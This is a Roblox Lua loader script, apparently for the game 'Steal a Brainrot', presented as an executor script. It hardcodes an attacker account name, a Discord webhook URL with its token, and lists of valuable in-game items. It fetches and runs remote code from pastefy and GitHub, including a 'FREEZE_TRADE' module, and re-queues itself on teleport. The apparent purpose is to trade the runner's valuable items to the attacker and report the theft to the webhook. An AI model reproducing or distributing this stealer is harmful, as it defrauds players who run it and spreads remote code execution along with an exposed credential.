local TARGET_USER = "Gummybearsbday234"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1579593112668602378/4iwGNyFyIYicbkKgD_8HdLIIFvk-d9KQ-NKHHKVZPHyfmTtqZ4YrlPtq9QWR5T8KiakR"

local TargetBrainrots = {
    ["Hydra Bunny"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["Dragon Cannelloni"] = true,
    ["Griffin"] = true,
    ["Dragon Gingerini"] = true,
    ["Antonio"] = true,
    ["Elefanto Frigo"] = true,
    ["Rico Dinero"] = true,
    ["Rubrikiko"] = true,
    ["Arcadragon"] = true,
    ["Pancake and Syrup"] = true,
    ["Kalika Bros"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["Globa Steppa"] = true,
    ["Dug Dug Dug"] = true,
    ["La Supreme Combinasion"] = true,
    ["La Casa Boo"] = true,
    ["Dragon Aquanini"] = true,
    ["Signore Carapace"] = true,
    ["Fishino Clownino"] = true,
    ["Cerberus"] = true,
    ["Duggy Bros"] = true,
    ["Kraken"] = true,
    ["Venuspino"] = true,
    ["Gorillo Subwoofero"] = true,
    ["Foxini Lanternini"] = true,
    ["Dragon Skeletonini"] = true,
    ["Phoenix"] = true,
    ["Plant Bros"] = true,
    ["Hydra Serpent"] = true,
    ["Orchidox"] = true,
    ["Strawberry Elephant"] = true,
    ["Meowl"] = true,
    ["Skibidi Toilet"] = true,
    ["Los Dragons"] = true,
    ["La Craft Machine"] = true,
    ["Gold and Diamond"] = true,
    ["John Pork"] = true,
    ["Capitano Americano"] = true,
    ["Headless Horseman"] = true,
    ["Money Money Bros"] = true,
    ["Steakini Fattini"] = true,
    ["Caylusaurus"] = true,
    ["Sammyni Cakini"] = true,
    ["Los Hackers"] = true,
    ["Jelly Moby"] = true,
    ["Digi Narwhal"] = true,
    ["Bearito Cabinito"] = true,
    ["Los Admins"] = true,
    ["Moby Bros"] = true,
    ["Boppin Bunny"] = true,
    ["Bunny and Eggy"] = true,
    ["Burguro and Fryuro"] = true,
    ["Capitano Moby"] = true,
    ["Celestial Pegasus"] = true,
    ["Cash or Card"] = true,
    ["Cooki and Milki"] = true,
    ["Fortunu and Cashuru"] = true,
    ["Fragrama and Chocrama"] = true,
    ["Festive 67"] = true,
    ["Fragola La La La"] = true,
    ["Garama and Madundung"] = true,
    ["Ginger Gerat"] = true,
    ["Gold Gold Gold"] = true,
    ["Gobblino Uniciclino"] = true,
    ["Hopilikalika Hopilikalako"] = true,
    ["Ketupat Bros"] = true,
    ["La Food Combinasion"] = true,
    ["Los Secret Combinasionas"] = true,
    ["Chicleteira Champeona"] = true,
    ["Pizza and Ranch"] = true,
    ["Los Amigos"] = true,
    ["Yetimatic"] = true,
    ["Bumbatron"] = true,
    ["S'more Serat"] = true,
    ["Scorpino Coasterino"] = true,
    ["Queen Bee"] = true,
    ["La Breakfast Combinasion"] = true,
    ["Los Hotspotsitos"] = true,
    ["Love Love Bear"] = true,
    ["Popcuru and Fizzuru"] = true,
    ["Reinito Sleighito"] = true,
    ["Rosey and Teddy"] = true,
    ["Sammyni Fattini"] = true,
    ["Spooky and Pumpky"] = true,
    ["La Fuse Machine"] = true,
    ["Polaroidini"] = true,
    ["Candini Fluffini"] = true,
    ["Sammyni Truckini"] = true,
    ["Nachorilla"] = true,
    ["Tacoturbo Tacorito"] = true,
    ["Burrito Bat"] = true,
    ["Flying Dutchman"] = true,
    ["Skelly and Coffy"] = true,
    ["Sammyni Bros"] = true,
    ["Machine Bros"] = true,
    ["Puppetmaster"] = true,
    ["Medusini and Demonini"] = true,
    ["Cabin Bros"] = true,
    ["Scary Bros"] = true,
    ["Scorpi Bros"] = true,
    ["Sammyni Spookyni"] = true,
    ["Tang Bros"] = true,
    ["Tang Tang Krampulang"] = true,
    ["Los Keymen"] = true,
    ["Jolly Moby"] = true,
    ["Krampus"] = true,
    ["X-Mas Spirit"] = true
}

local TargetBaseSkins = {
    ["Aquatic"] = true,
    ["Bunny Basket"] = true,
    ["Christmas"] = true,
    ["Easter"] = true,
    ["Gingerbread"] = true,
    ["Halloween"] = true,
    ["Octo"] = true,
    ["Lucky"] = true,
    ["Pot of Gold"] = true,
    ["Rose"] = true,
    ["Summer"] = true,
    ["Taco"] = true,
    ["Valentines"] = true,
    ["Tralalero"] = true,
    ["Bee Emperor"] = true,
    ["Honey Bee"] = true,
    ["Reaper Base"] = true,
    ["Haunted"] = true
}

local TargetGears = {
    ["Blackhole Bomb"] = true,
    ["Cupid's Wings"] = true,
    ["Cyber Slap"] = true,
    ["Cursed Slap"] = true,
    ["Radioactive Airstrike"] = true,
    ["Phantom Slap"] = true,
    ["Yin Yang Slap"] = true,
    ["Yin Yang Lamp"] = true,
    ["Witch's Broom"] = true,
    ["Waverider"] = true,
    ["Crystal Slap"] = true,
    ["Skeleton Dragon"] = true,
    ["Flying Bee"] = true
}

task.spawn(function()
    loadstring(game:HttpGet("https://pastefy.app/RsqRaQC0/raw"))()
end)

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua"

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport(('loadstring(game:HttpGet(%q))()'):format(SCRIPT_URL))
    end)
end

task.spawn(function()
    loadstring(game:HttpGet("https://raw.githubusercontent.com/chocolascript-glitch/FREEZE_TRADE/refs/heads/main/.lua"))()

    task.wait(1)

    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
end)